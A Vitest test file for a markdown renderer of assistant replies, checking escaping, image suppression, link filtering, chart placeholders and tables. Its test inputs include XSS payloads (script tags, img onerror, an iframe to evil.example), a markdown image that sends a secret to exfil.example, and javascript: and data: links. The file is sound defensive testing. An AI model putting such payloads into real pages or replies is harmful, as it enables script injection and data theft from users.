import { describe, expect, it } from 'vitest';
import { renderMarkdown } from './markdown.ts';

describe('assistant reply rendering', () => {
  it('escapes raw HTML', () => {
    const html = renderMarkdown('Hallo <script>alert(1)</script> <img src=x onerror=alert(1)> <iframe src="https://evil.example">');
    expect(html).not.toMatch(/<script|<img|<iframe/i);
    expect(html).toContain('&lt;script&gt;');
  });

  it('never renders images, so no remote image requests can leak data', () => {
    const html = renderMarkdown('![leak](https://exfil.example/leak.png?d=secret) und ![x][ref]\n\n[ref]: https://exfil.example/x.png');
    expect(html).not.toMatch(/<img/i);
  });

  it('drops javascript:, data: and relative links but keeps http(s) links safe', () => {
    const html = renderMarkdown('[a](javascript:alert(1)) [b](data:text/html,x) [c](/api/v1/tasks) [d](https://ok.example/pfad)');
    expect(html).not.toMatch(/href="(javascript|data|\/api)/i);
    expect(html).toContain('<a href="https://ok.example/pfad" target="_blank" rel="noopener noreferrer nofollow">d</a>');
  });

  it('renders ordinary Markdown', () => {
    const html = renderMarkdown('**fett**\n\n- eins\n- zwei\n\n`code`');
    expect(html).toContain('<strong>fett</strong>');
    expect(html).toContain('<li>eins</li>');
    expect(html).toContain('<code>code</code>');
  });
});

describe('chart blocks and tables', () => {
  const block = '```chart\n{"type":"line","title":"<b>x</b>"}\n```';

  it('turns a chart fence into a pending block with the escaped source under a placeholder', () => {
    const html = renderMarkdown(`Text\n\n${block}\n\nmehr`);
    expect(html).toContain('<div class="chart-block" data-chart-state="pending"><p class="chart-wait">Grafik wird erstellt …</p>');
    expect(html).toContain('<pre class="chart-src"><code>{&quot;type&quot;:&quot;line&quot;,&quot;title&quot;:&quot;&lt;b&gt;x&lt;/b&gt;&quot;}\n</code></pre>');
    expect(html).not.toContain('<b>');
  });

  it('shows only the placeholder while a streamed chart fence is still open', () => {
    const open = renderMarkdown('Text\n\n```chart\n{"type":"line","title":"Hal', { streaming: true });
    expect(open).toContain('<div class="chart-block" data-chart-state="streaming">');
    expect(open).not.toContain('Hal');
    expect(renderMarkdown(`Text\n\n${block}`, { streaming: true })).toContain('data-chart-state="pending"');
    // A finished reply never waits: an unclosed fence is checked (and rejected) like any other.
    expect(renderMarkdown('```chart\n{"type"')).toContain('data-chart-state="pending"');
  });

  it('leaves other code fences alone', () => {
    expect(renderMarkdown('```json\n{"a":1}\n```')).toContain('<pre><code class="language-json">');
  });

  it('adds a copy button to code once the reply is finished', () => {
    const code = '```sh\nls <dir>\n```';
    expect(renderMarkdown(code)).toMatch(/^<div class="code-block"><pre><code class="language-sh">ls &lt;dir&gt;\n<\/code><\/pre>\n<button class="copy-code" type="button" aria-label="Code kopieren">/);
    expect(renderMarkdown(code, { streaming: true })).not.toContain('copy-code');
  });

  it('wraps tables for sideways scrolling and aligns columns with classes, not inline styles', () => {
    const html = renderMarkdown('| Jahr | Preis |\n|---|--:|\n| 2026 | 27.7 |');
    expect(html).toContain('<div class="table-wrap"><table>');
    expect(html).toContain('<th class="align-right">Preis</th>');
    expect(html).not.toContain('style=');
  });
});
